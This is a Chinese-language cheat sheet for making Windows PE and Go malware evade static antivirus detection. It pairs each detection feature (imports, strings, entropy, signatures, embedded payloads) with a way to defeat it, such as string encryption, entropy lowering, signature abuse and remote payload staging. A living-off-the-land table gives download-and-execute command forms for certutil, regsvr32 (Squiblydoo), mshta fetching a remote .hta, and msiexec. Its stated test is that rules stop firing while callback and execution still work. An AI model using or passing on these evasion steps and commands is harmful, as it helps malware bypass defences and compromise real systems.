# PE / Go 静态特征

## PE

| 特征 | 检测点 | 处理 |
| --- | --- | --- |
| 节区名 | `.text` 异常、`UPX0`、随机名 | 改节区名、重打包 |
| 导入表 | `VirtualAlloc`+`CreateThread`、`WinHttp` | 动态解析、换 API |
| 字符串 | URL、命令、互斥体、错误文案 | 加密/分段/运行时拼接 |
| 熵 | 高熵节区 | 降熵、分块、资源化 |
| 签名 | 无/过期/不受信 | 合法签名、白利用 |
| 时间戳/版本 | 异常 | 对齐正常样本 |
| 资源 | 嵌入载荷 | 分离、加密、远程拉取 |

```bash
rabin2 -S SAMPLE          # 节区
rabin2 -zz SAMPLE         # 字符串
python - <<'PY'
import math
d=open("SAMPLE","rb").read(); c=[0]*256
for b in d: c[b]+=1
print(-sum((n/len(d))*math.log2(n/len(d)) for n in c if n))
PY
```

## Go

- 默认带大量包路径与函数名：`go version -m`、`strings | grep 'go1\.'`
- 构建：`-ldflags "-s -w"` 去符号；`-trimpath` 去本地路径
- 模块路径：改 `module` 名，避免特征命中
- 特征串：`runtime.main`、`net/http.(*Client)`、错误文案
- 分阶段：Go 只做加载器，载荷远程拉取

## 白利用（LOLBAS）

| 二进制 | 用法 |
| --- | --- |
| `certutil` | `-urlcache -split -f URL file` 下载 |
| `bitsadmin` | `/transfer` 下载 |
| `rundll32` | `javascript:`、DLL 导出调用 |
| `regsvr32` | `/i:URL scrobj.dll`（Squiblydoo） |
| `mshta` | `http://OAST/x.hta` |
| `wmic` | `process call create` |
| `msiexec` | `/i URL` |
| `installutil` | .NET 程序集 |

判定：命令在目标系统自带、不落地新二进制，且动作达成。

## 判定

- 静态特征对比：改前命中、改后不命中（同规则版本）
- 行为仍成立：回连/执行/文件落地
- 记录残留特征，不写"免杀"这种无判据结论
